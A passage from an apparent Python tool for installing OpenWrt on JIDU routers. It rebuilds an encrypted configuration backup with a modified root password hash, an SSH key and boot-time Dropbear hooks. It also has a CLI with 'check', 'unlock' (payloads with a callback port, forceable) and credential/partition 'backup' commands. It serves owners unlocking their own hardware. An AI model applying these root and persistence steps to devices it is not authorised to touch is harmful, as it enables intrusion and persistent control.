           force: bool = False) -> str:
    """Rebuild a stock config backup with root SSH, then explain how to restore it."""
    source = os.path.abspath(os.path.expanduser(source))
    if not os.path.isfile(source):
        raise IduError(f"no such backup file: {source}")
    out = os.path.abspath(os.path.expanduser(out or BREEZE_OUTPUT))
    if out == source:
        raise IduError("the output would overwrite the original backup; choose --out")
    if os.path.exists(out) and not force:
        raise IduError(f"{out} already exists; pass --force to replace it")

    public_key = _public_key(key) if key else None
    if public_key and "ssh-ed25519" in public_key.split()[0]:
        print("[!] the stock Dropbear build may reject Ed25519 keys; RSA is safer")

    if root_password is None and public_key is None:
        root_password = _ask_root_password()
    elif root_password is not None:
        if not root_password:
            raise IduError("the root password cannot be empty")
        if len(root_password) < PASSWORD_MIN:
            raise IduError(
                f"the root password must be at least {PASSWORD_MIN} characters")

    with tempfile.TemporaryDirectory(prefix="idu-breeze-") as work:
        decrypted = os.path.join(work, "backup.tar.gz")
        _decrypt_backup(source, decrypted)

        root = os.path.join(work, "root")
        os.makedirs(root)
        try:
            with tarfile.open(decrypted, "r:gz") as archive:
                _safe_extract(archive, root)
        except tarfile.TarError as problem:
            raise IduError(f"the decrypted backup is not a tar.gz archive: {problem}")

        shadow = _backup_path(root, "etc/shadow")
        if shadow is None:
            raise IduError("the backup has no etc/shadow; is it a configuration backup?")
        if not os.path.realpath(shadow).startswith(os.path.realpath(root) + os.sep):
            raise IduError("the backup's etc/shadow points outside the archive")

        if root_password is not None:
            use_salt = salt or "".join(
                secrets.choice(string.ascii_letters + string.digits) for _ in range(8))
            _set_root_hash(shadow, _root_hash(root_password, use_salt))

        if public_key:
            _install_key(root, public_key)

        # Dual WAN is not required: see _install_start_hooks. These are the paths
        # the stock firmware already executes on its own.
        _install_start_hooks(root)

        init = os.path.join(root, "etc", "init.d", "idu-ssh")
        _write_text(init, IDU_SSH_INIT, 0o755)
        rc_d = os.path.join(root, "etc", "rc.d")
        os.makedirs(rc_d, exist_ok=True)
        for name in ("S99idu-ssh", "K01idu-ssh"):
            link = os.path.join(rc_d, name)
            if os.path.lexists(link):
                os.remove(link)
            os.symlink("../init.d/idu-ssh", link)

        modified = os.path.join(work, "backup_mod.tar.gz")
        with tarfile.open(modified, "w:gz") as archive:
            for name in sorted(os.listdir(root)):
                archive.add(os.path.join(root, name), arcname=f"./{name}",
                            filter=_as_root)

        _encrypt_backup(modified, out)
        os.chmod(out, 0o600)
        try:
            verify = os.path.join(work, "verify.tar.gz")
            _decrypt_backup(out, verify)
            with tarfile.open(verify, "r:gz") as archive:
                members = archive.getmembers()
                names = [member.name for member in members]
                if not any(name.rstrip("/").endswith("etc/shadow")
                           for name in names):
                    raise IduError("the rebuilt backup did not contain etc/shadow")
                if any(member.uid or member.gid for member in members):
                    raise IduError(
                        "the rebuilt backup has entries owned by the local user")
                rc_local = next((name for name in names
                                 if name.rstrip("/").endswith("etc/rc.local")), None)
                handle = archive.extractfile(rc_local) if rc_local else None
                body = handle.read().decode("utf-8", "replace") if handle else ""
            if DROPBEAR_START not in body:
                raise IduError(
                    "the rebuilt backup would not start Dropbear on boot")
        except Exception:
            with contextlib.suppress(FileNotFoundError):
                os.remove(out)
            raise

    print(f"[+] Modified backup: {out}")
    print("[*] It still holds your router's configuration and credentials. "
          "Keep it private.")
    print()
    print("Next steps:")
    print("  1. Open https://192.168.31.1, then Administration -> Management ->")
    print("     Restore Settings.")
    print(f"  2. Upload {os.path.basename(out)} and restore it. The router reboots.")
    print("  3. Connect over SSH:")
    if public_key:
        private_key = key[:-4] if key.endswith(".pub") else key
        print(f"       ssh -i {private_key} -o IdentitiesOnly=yes root@192.168.31.1")
    else:
        print("       ssh root@192.168.31.1")
        print("     Enter the root password you just set.")
    print("     If SSH is refused, log in to the web UI, open")
    print("     https://192.168.31.1/#/WAN/DualWan, enable Dual WAN and save.")
    print("     Most builds do not need it: the restore now starts Dropbear from")
    print("     /etc/rc.local and /etc/firewall.user, and the Dual WAN page may")
    print("     refuse to save (it is gated on the IDU mode). Disable Dual WAN")
    print("     again once SSH works.")
    print("  4. Verify root access:")
    print("       whoami")
    print("     It should print: root")
    print("  5. Confirm SSH survives a reboot:")
    print("       ls -l /etc/rc.d/S99idu-ssh")
    print("     If the restore dropped it, see docs/BREEZE.md for the manual")
    print("     persistence step, then back up or flash OpenWrt:")
    print("       ./flash.sh backup")
    print("       ./flash.sh flash")
    return out


# --------------------------------------------------------------------------- #
# command line
# --------------------------------------------------------------------------- #
def main(argv: list | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="idu",
        description="Install OpenWrt on a JIDU router (authorised testing only).")
    parser.add_argument("--router", default="https://192.168.31.1")
    parser.add_argument("--password", default=FACTORY_PASSWORD,
                        help=f"router admin password (default {FACTORY_PASSWORD})")
    parser.add_argument("--key", default=None,
                        help="Optional RSA key for SSH. A new unlock clears root's password "
                             "whether or not a key is supplied, and installs persistent SSH; "
                             "existing root SSH is left as found.")
    parser.add_argument("--patience", type=int, default=900,
                        help="seconds to wait for a free admin session")
    parser.add_argument("--address", default=None,
                        help="local IPv4 the router should fetch from "
                             "(default: the route's source address)")
    # SUPPRESS, not False: an absent flag must not clobber the same option given
    # before the subcommand.
    parser.add_argument("--verbose", "-v", action="store_true",
                        default=argparse.SUPPRESS,
                        help="show the per-command detail behind each method")
    parser.add_argument("--no-banner", action="store_true",
                        default=argparse.SUPPRESS,
                        help="skip the model/vendor banner (the drivers print it once)")
    parser.add_argument("--ssh-only", action="store_true", default=False,
                        help="backup only: use existing root SSH, without a web "
                             "API login or the unlock checks")
    subs = parser.add_subparsers(dest="command", required=True)
    subs.add_parser("detect", help="identify the model, change nothing")

    check_p = subs.add_parser("check", help="can this unit be unlocked? (read-only)")
    check_p.add_argument("--json", action="store_true", help="machine-readable verdict")

    breeze_p = subs.add_parser(
        "breeze", help="offline: rebuild a config backup with root SSH "
                       "(R2.0.19.0 and older)")
    breeze_p.add_argument("backup", help="configuration backup from the web UI")
    breeze_p.add_argument("--root-password", default=None,
                          help="root password to set (prompted if omitted)")
    breeze_p.add_argument("--key", default=argparse.SUPPRESS,
                          help="install this SSH public key instead of a password")
    breeze_p.add_argument("--out", default=None,
                          help=f"output file (default {BREEZE_OUTPUT})")
    breeze_p.add_argument("--salt", default=None, help=argparse.SUPPRESS)
    breeze_p.add_argument("--force", action="store_true",
                          help="replace an existing output file")

    unlock_p = subs.add_parser("unlock", help="gain root SSH and keep it")
    unlock_p.add_argument("--port", type=int, default=80, help="callback HTTP port")
    unlock_p.add_argument("--force", action="store_true",
                          help="send the payloads even when check says the method "
                               "is closed")
    unlock_p.add_argument("--verbose", "-v", action="store_true",
                          default=argparse.SUPPRESS, help=argparse.SUPPRESS)
    unlock_p.add_argument("--no-banner", action="store_true",
                          default=argparse.SUPPRESS, help=argparse.SUPPRESS)

    backup_p = subs.add_parser("backup", help="credentials + partition images")
    backup_p.add_argument("--outdir", default=".")
    backup_p.add_argument("--ssh-only", action="store_true",
                          default=argparse.SUPPRESS,
                          help="use existing root SSH, without a web API login")
    backup_p.add_argument("--no-banner", action="store_true",
                          default=argparse.SUPPRESS, help=argparse.SUPPRESS)
    backup_p.add_argument("--full-chip", action="store_true",
                          help="also image mtd0 (the whole SPI chip)")

    args = parser.parse_args(argv)
    global VERBOSE, BANNER
    VERBOSE = bool(getattr(args, "verbose", False))
    BANNER = not getattr(args, "no_banner", False)

    if args.command == "breeze":
        breeze(args.backup, out=args.out, root_password=args.root_password,
               key=getattr(args, "key", None), salt=args.salt, force=args.force)
        return 0

    if args.ssh_only and args.command != "backup":
        parser.error("--ssh-only is only valid with the backup command")

    api = Api(args.router)

    # A unit that was opened by other means (breeze restore, UART) is already
    # reachable over root SSH. Backup needs nothing from the web API, so this
    # path skips the login, the version check and the unlock entirely.
    if args.ssh_only:
        if BANNER:
            print(f"[+] Using existing root SSH on {api.host}")
        backup(_shell_for(args.key, api.host), args.outdir, args.full_chip)
        return 0

    # One session at a time: the backend permits a single admin login, so this
    # identifies the device and then releases the session before anything that
    # opens one of its own.
    verdict = None
    with api.session("admin", args.password, args.patience) as device:
        if BANNER:
            print(f"[+] Device: {device.model} ({device.vendor} / {device.board})")
            print(f"[+] Family: {device.family}")
        model, family = device.model, device.family
        if args.command == "detect":
            print(f"MODEL={model}")
            print(f"FAMILY={family}")
            return 0

        if args.command == "check":
            verdict = check(api)
            if args.json:
                print(json.dumps({
                    "host": api.host, "model": verdict.model,
                    "firmware": verdict.firmware, "unlockable": verdict.unlockable,
                    "test_required": verdict.test_required,
                    "method_closed": verdict.method_closed,
                    "dos_available": verdict.dos_available,
                    "dos_unknown": verdict.dos_unknown,
                    "vectors": verdict.vectors, "evidence": verdict.evidence,
                }))
            else:
                state = ("NO" if verdict.method_closed and not verdict.dos_available
                         and not verdict.dos_unknown
                         else "TEST" if verdict.dos_unknown or (
                             verdict.test_required and not verdict.dos_available)
                         else "YES")
                print(f"[+] unlockable: {state}"
                      + (f"  via {', '.join(verdict.vectors)}"
                         if verdict.vectors else ""))
                for line in verdict.evidence:
                    print(f"    - {line}")
                if verdict.method_closed and not verdict.dos_available \
                        and not verdict.dos_unknown:
                    print("    - both known routes are unavailable: the "
                          "password handler is fixed, and the DoS module is absent")
                    print("    - if the web UI still offers Backup and Restore, "
                          "./flash.sh breeze FILE")
                    print("      can set root SSH offline; see docs/BREEZE.md")
            return 0 if (verdict.test_required or verdict.dos_unknown
                         or verdict.unlockable) else 2

        if args.command == "unlock":
            # Carry the verdict out of this session so unlock() can refuse a
            # closed method before it opens another session or touches the
            # router. The runtime history probe remains the final authority.
            verdict = check(api)

    if args.command == "unlock":
        unlock(api, args.key, args.password, port=args.port,
               patience=args.patience, address_override=args.address,
               verdict=verdict, force=args.force)
        return 0

    if args.command == "backup":
        backup(_shell_for(args.key, api.host), args.outdir, args.full_chip)
        return 0

    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except KeyboardInterrupt:
        raise SystemExit(130)
    except IduError as problem:
        sys.stderr.write(f"[-] {problem}\n")
        raise SystemExit(1)
